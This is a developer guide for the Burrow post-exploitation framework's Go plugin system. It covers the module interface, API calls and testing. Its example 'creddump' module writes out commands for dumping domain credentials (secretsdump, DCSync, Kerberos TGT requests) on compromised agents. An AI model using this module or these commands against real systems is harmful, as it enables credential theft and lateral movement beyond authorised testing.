# Burrow Plugin System — Developer Guide

The Burrow plugin system allows you to extend the framework with custom post-exploitation modules. Plugins are Go packages that implement the `Module` interface and register themselves at startup via `init()`.

## Architecture

```
+-----------------------------------------------------------------+
|  Burrow Server                                                   |
|  +-------------+  +-------------+  +----------------+           |
|  |  TUI        |  |  Web API    |  |  Automation    |           |
|  +------+------+  +------+------+  +-------+--------+           |
|         |                |                    |                  |
|  +------+----------------+--------------------+--------+         |
|  |           Plugin Registry                              |     |
|  |  +-----------+  +-----------+  +---------------+       |     |
|  |  | portscan  |  |  custom   |  |   ...         |       |     |
|  |  +-----------+  +-----------+  +---------------+       |     |
|  +----------------------------------------------------------+     |
|                     |                                              |
|  +------------------+------------------------------------------+  |
|  |         Session Manager (Exec/Upload)                      |  |
|  +-------------------------------------------------------------+  |
|                     |                                              |
|  +------------------+------------------------------------------+  |
|  |              Burrow Agent                                  |  |
|  +-------------------------------------------------------------+  |
+-----------------------------------------------------------------+
```

Plugins execute on the **server** side, using the session manager's `ExecFunc` and `UploadFunc` to dispatch work to connected agents. The agent itself does not load plugins — it receives commands through the binary protocol.

## Module Interface

Every plugin must implement `plugin.Module`:

```go
type Module interface {
    // Name returns the unique module identifier (e.g., "mimikatz", "portscan").
    Name() string

    // Description returns a brief description of the module.
    Description() string

    // Author returns the module author.
    Author() string

    // Options returns the configurable parameters for this module.
    Options() []Option

    // Run executes the module against a target session.
    // The context carries the session ID and operator identity.
    // Returns output text and any error.
    Run(ctx context.Context, env *Environment) (string, error)
}
```

## Option Structure

Options define the module's configurable parameters:

```go
type Option struct {
    Name        string `json:"name"`
    Description string `json:"description"`
    Required    bool   `json:"required"`
    Default     string `json:"default,omitempty"`
}
```

- **Required**: If `true` and the user doesn't provide a value, `plugin.Run()` returns an error.
- **Default**: If provided and the user doesn't set the option, the default is applied automatically.

## Environment Structure

The `Environment` struct provides modules with access to session management:

```go
type Environment struct {
    SessionID  string
    Operator   string
    Params     map[string]string
    ExecFunc   func(sessionID, command string) (string, error)
    UploadFunc func(sessionID, remotePath string, data []byte) error
}
```

- **SessionID**: The target agent session identifier.
- **Operator**: The operator who triggered the module.
- **Params**: User-provided option values (with defaults applied).
- **ExecFunc**: Execute a command on the target agent. Returns output and error.
- **UploadFunc**: Upload a file to the target agent. Takes remote path and file bytes.

## Creating a Plugin

### Step 1: Create the Package

Place your plugin in `internal/plugin/stdlib/` (for bundled plugins) or in a separate module that imports `github.com/loudmumble/burrow/internal/plugin`.

```go
package stdlib

import (
    "context"
    "fmt"

    "github.com/loudmumble/burrow/internal/plugin"
)

// MyModule implements a custom post-exploitation module.
type MyModule struct{}

func init() {
    plugin.Register(&MyModule{})
}
```

### Step 2: Implement the Interface

```go
func (m *MyModule) Name() string {
    return "my_module"
}

func (m *MyModule) Description() string {
    return "Does something useful on the target."
}

func (m *MyModule) Author() string {
    return "Your Name"
}

func (m *MyModule) Options() []plugin.Option {
    return []plugin.Option{
        {Name: "target", Description: "Target IP or hostname", Required: true},
        {Name: "verbose", Description: "Enable verbose output", Default: "false"},
    }
}

func (m *MyModule) Run(ctx context.Context, env *plugin.Environment) (string, error) {
    target := env.Params["target"]
    verbose := env.Params["verbose"]

    // Use ExecFunc to run commands on the agent
    output, err := env.ExecFunc(env.SessionID, fmt.Sprintf("nmap -sV %s", target))
    if err != nil {
        return "", fmt.Errorf("exec: %w", err)
    }

    // Use UploadFunc to transfer files to the agent
    // data := []byte("...")
    // err = env.UploadFunc(env.SessionID, "/tmp/file.txt", data)

    if verbose == "true" {
        return fmt.Sprintf("Target: %s\nOutput: %s", target, output), nil
    }
    return output, nil
}
```

### Step 3: Register the Plugin

The `init()` function automatically registers your module when the package is imported. Ensure the package is imported in your build:

```go
import _ "github.com/loudmumble/burrow/internal/plugin/stdlib"
```

### Step 4: Verify

Build and run Burrow. Your module should appear in the plugin list:

```bash
go build -o burrow ./cmd/burrow
./burrow server --list-plugins
```

## Using Plugins

### Via Web API

```bash
# List available modules
curl -H "Authorization: Bearer $TOKEN" http://localhost:11601/api/sessions/$SESSION/plugins

# Run a module
curl -X POST -H "Authorization: Bearer $TOKEN" \
  -H "Content-Type: application/json" \
  -d '{"module":"portscan","params":{"target":"10.0.0.1","ports":"22,80,443"}}' \
  http://localhost:11601/api/sessions/$SESSION/plugins/run
```

### Via TUI

From the Burrow TUI, select a session and navigate to the Plugins menu. Choose a module, set parameters, and execute.

## Example: Credential Dumping Module

```go
package stdlib

import (
    "context"
    "fmt"
    "strings"

    "github.com/loudmumble/burrow/internal/plugin"
)

type CredDumpModule struct{}

func init() {
    plugin.Register(&CredDumpModule{})
}

func (m *CredDumpModule) Name() string { return "creddump" }
func (m *CredDumpModule) Description() string {
    return "Extract credentials from the target system."
}
func (m *CredDumpModule) Author() string { return "Burrow Team" }

func (m *CredDumpModule) Options() []plugin.Option {
    return []plugin.Option{
        {Name: "method", Description: "Extraction method (secrets, dcsync, kerberos)", Required: true},
        {Name: "output", Description: "Output file path on agent", Default: "/tmp/creds.txt"},
    }
}

func (m *CredDumpModule) Run(ctx context.Context, env *plugin.Environment) (string, error) {
    method := env.Params["method"]
    output := env.Params["output"]

    var cmd string
    switch strings.ToLower(method) {
    case "secrets":
        cmd = fmt.Sprintf("secretsdump.py -just-dc %s 2>/dev/null | tee %s", env.SessionID, output)
    case "dcsync":
        cmd = fmt.Sprintf("python3 /opt/tools/dcsync.py --output %s", output)
    case "kerberos":
        cmd = fmt.Sprintf("getTGT.py domain/user -kno-dce -dc-ip 10.0.0.1 | tee %s", output)
    default:
        return "", fmt.Errorf("unknown method: %s", method)
    }

    result, err := env.ExecFunc(env.SessionID, cmd)
    if err != nil {
        return "", fmt.Errorf("%s: %w", method, err)
    }
    return result, nil
}
```

## Best Practices

1. **Use meaningful names**: Module names should be unique and descriptive (e.g., "portscan", "creddump", "mimikatz").
2. **Validate inputs**: Always validate user-provided parameters before constructing commands.
3. **Handle errors gracefully**: Return descriptive errors that help operators diagnose issues.
4. **Respect context cancellation**: Check `ctx.Done()` in long-running operations.
5. **Use ExecFunc for commands**: Never spawn processes directly — always route through the agent.
6. **Use UploadFunc for files**: Transfer files through the established session, not raw network calls.
7. **Keep modules focused**: Each module should do one thing well. Compose multiple modules for complex workflows.

## Testing Plugins

```go
func TestPortscanModule(t *testing.T) {
    mod := &PortscanModule{}

    // Verify interface compliance
    if mod.Name() != "portscan" {
        t.Errorf("expected name 'portscan', got %q", mod.Name())
    }

    // Test with mock environment
    env := &plugin.Environment{
        SessionID: "test-session",
        Params: map[string]string{
            "target": "10.0.0.1",
            "ports":  "22,80",
            "os":     "linux",
        },
        ExecFunc: func(sessionID, command string) (string, error) {
            return "[+] 22 open\n[-] 80 closed", nil
        },
    }

    output, err := mod.Run(context.Background(), env)
    if err != nil {
        t.Fatalf("unexpected error: %v", err)
    }
    if !strings.Contains(output, "22 open") {
        t.Errorf("expected '22 open' in output, got: %s", output)
    }
}
```

## Distribution

Bundled plugins live in `internal/plugin/stdlib/` and are compiled into the Burrow binary. For external distribution:

1. Create a separate Go module that imports `github.com/loudmumble/burrow/internal/plugin`
2. Register your modules in `init()`
3. Users import your module in their custom Burrow build

```go
// In a custom main.go or build
import (
    _ "github.com/loudmumble/burrow/internal/plugin/stdlib"
    _ "github.com/your-org/custom-burrow-plugins"
)
```

## Reference: Built-in Modules

| Module | Description | Options |
|--------|-------------|---------|
| `portscan` | Scan ports using OS-native tools | `target` (required), `ports` (required), `os` (default: linux) |
